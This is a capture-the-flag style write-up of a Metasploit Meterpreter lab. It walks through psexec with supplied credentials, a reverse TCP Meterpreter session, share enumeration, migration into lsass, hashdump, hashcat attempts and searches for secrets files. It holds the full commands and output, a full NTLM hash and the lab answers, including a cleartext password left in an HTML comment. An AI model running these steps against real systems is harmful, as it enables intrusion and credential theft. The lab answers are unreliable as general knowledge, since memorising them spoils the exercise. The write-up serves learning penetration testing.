# Metasploit: Meterpreter 




## Task 1 - 4 

Learning tasks, with no assignment questions.  


## Task 5: Post-Exploitation Challenge  

### Q: What is the computer name?<br />
A:  <br />

How I got there:    
```bash
root@ip-10-67-104-21:~# msfconsole
#...
msf > use exploit/windows/smb/psexec
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
msf exploit(windows/smb/psexec) > show options
#... 
msf exploit(windows/smb/psexec) > set RHOSTS 10.67.152.150
RHOSTS => 10.67.152.150
msf exploit(windows/smb/psexec) > set SMBUser ballen
SMBUser => ballen
msf exploit(windows/smb/psexec) > set SMBPass Password1
SMBPass => Password1
msf exploit(windows/smb/psexec) > run
[*] Started reverse TCP handler on 10.67.104.21:4444 
[*] 10.67.152.150:445 - Connecting to the server...
[*] 10.67.152.150:445 - Authenticating to 10.67.152.150:445 as user 'ballen'...
[*] 10.67.152.150:445 - Selecting PowerShell target
[*] 10.67.152.150:445 - Executing the payload...
[+] 10.67.152.150:445 - Service start timed out, OK if running a command or non-service executable...
[*] Sending stage (207036 bytes) to 10.67.152.150
/opt/metasploit-framework/embedded/lib/ruby/gems/3.4.0/gems/recog-3.1.37/lib/recog/fingerprint/regexp_factory.rb:34: warning: nested repeat operator '+' and '?' was replaced with '*' in regular expression
[*] Meterpreter session 1 opened (10.67.104.21:4444 -> 10.67.152.150:49821) at 2026-12-01 22:08:37 +0000
meterpreter > pwd
C:\Windows\system32
meterpreter > help
#...
meterpreter > sysinfo
Computer        : ACME-TEST
OS              : Windows Server 2019 (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Domain          : FLASH
Logged On Users : 7
Meterpreter     : x86/windows
```

#### Q: What is the target domain?
A: FLASH


#### Q: What is the name of the share likely created by the user?
A: speedster

```bash
meterpreter > background
[*] Backgrounding session 1...

msf exploit(windows/smb/psexec) > sessions 

Active sessions
===============

  Id  Name  Type                     Information                      Connection
  --  ----  ----                     -----------                      ----------
  1         meterpreter x86/windows  NT AUTHORITY\SYSTEM @ ACME-TEST  10.67.104.21:4444 -> 10.67.152.150:49821 (10.67.152.150)

#...
msf exploit(windows/smb/psexec) > search enum_shares

Matching Modules
================

   #  Full Name                        Disclosure Date  Rank    Check  Name
   -  ---------                        ---------------  ----    -----  ----
   0  post/windows/gather/enum_shares  .                normal  No     Windows Gather SMB Share Enumeration via Registry

msf exploit(windows/smb/psexec) > use post/windows/gather/enum_shares
msf post(windows/gather/enum_shares) > show options 

Module options (post/windows/gather/enum_shares):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   CURRENT  true             yes       Enumerate currently configured shares
   ENTERED  true             yes       Enumerate recently entered UNC Paths in the Run Dialog
   RECENT   true             yes       Enumerate recently mapped shares
   SESSION  -1               yes       The session to run this module on

View the full module info with the info, or info -d command.

msf post(windows/gather/enum_shares) > set SESSION 1 
#.. see above -- our initial meterpreter > session id = 1

msf post(windows/gather/enum_shares) > run
[*] Running module against ACME-TEST (10.67.152.150)
[*] The following shares were found:
[*] 	Name: SYSVOL
[*] 	Path: C:\Windows\SYSVOL\sysvol
[*] 	Remark: Logon server share 
[*] 	Type: DISK
[*] 
[*] 	Name: NETLOGON
[*] 	Path: C:\Windows\SYSVOL\sysvol\FLASH.local\SCRIPTS
[*] 	Remark: Logon server share 
[*] 	Type: DISK
[*] 
[*] 	Name: speedster
[*] 	Path: C:\Shares\speedster
[*] 	Type: DISK
[*] 
[*] Post module execution completed
```



#### Q: What is the NTLM hash of the jchambers user?
A: 6959****************************

```bash 
meterpreter > hashdump
[-] priv_passwd_get_sam_hashes: Operation failed: Incorrect function.
meterpreter > getsystem
[-] Already running as SYSTEM
msf post(windows/gather/enum_shares) > sessions -i 1 
meterpreter> ps 

Process List
============

 PID   PPID  Name                   Arch  Session  User                          Path
 ---   ----  ----                   ----  -------  ----                          ----
 #...
 608   500   lsass.exe              x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\lsass.exe
 #...

meterpreter> migrate 608 
[*] Migrating from 3080 to 608...
[*] Migration completed successfully.
meterpreter > hashdump
Administrator:500:********************************:xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx:::
#...
jchambers:1114:********************************:xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx:::
#...
meterpreter > 
```

#### Q: What is the cleartext password of the jchambers user?
A: Tr******

<!-- Trustno1 -->
   

Tried different modes with Hashcat, like NTLM. NetNTLMv2 from the project's github list: 
https://github.com/hashcat/hashcat/blob/master/docs/hashcat-example-hashes.md
```bash 
root@ip-10-67-104-21:~# echo "69596c7aa1e8daee17f8e78870e25a5c" > j_hash.txt
root@ip-10-67-104-21:~# hashcat -m 1000 -a 0 /usr/share/wordlists/rockyou.txt j_hash.txt 
#... Token length exception 
root@ip-10-67-104-21:~# hashcat -m 5600 -a 0 /usr/share/wordlists/rockyou.txt j_hash.txt 

hashcat (v6.2.6) starting
OpenCL API (OpenCL 3.0 PoCL 5.0+debian  Linux, None+Asserts, RELOC, SPIR, LLVM 16.0.6, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
==================================================================================================================================================
* Device #1: cpu-haswell-AMD EPYC 7571, 1410/2884 MB (512 MB allocatable), 2MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256

Counted lines in /usr/share/wordlists/rockyou.txtInsufficient memory available
Insufficient memory available
Segmentation fault
```

Turned out the rainbow table approach using crackstation.net, as suggested by the module, worked well for this hash, as a workaround for the above failed attempt. <br />
<img src="images/" width="800" /><br />


#### Q: Where is the "secrets.txt"  file located? (Full path of the file)? 
A: c:\Program Files (x86)\Windows Multimedia Platform\secrets.txt

```bash 
meterpreter > search -f secrets.txt
Found 1 result...
=================

Path                                                            Size (bytes)  Modified (UTC)
----                                                            ------------  --------------
C:\Program Files (x86)\Windows Multimedia Platform\secrets.txt  35            2021-07-30 07:44:27 +0000

meterpreter > 
```

#### Q: What is the Twitter password revealed in the "secrets.txt" file?
A: KD**********

```bash 
meterpreter > cat "c:\Program Files (x86)\Windows Multimedia Platform\secrets.txt"
My Twitter password is KD**********
```


#### Q: Where is the "realsecret.txt" file located? (Full path of the file)
A: c:\inetpub\wwwroot\realsecret.txt

```bash 
meterpreter > search -f realsecret.txt
Found 1 result...
=================

Path                               Size (bytes)  Modified (UTC)
----                               ------------  --------------
c:\inetpub\wwwroot\realsecret.txt  34            2021-07-30 08:30:24 +0000
```


#### Q: What is the real secret?
A: The Flash is the fastest man alive

```bash 
meterpreter > cat "c:\inetpub\wwwroot\realsecret.txt"
The Flash is the fastest man alive 
```


































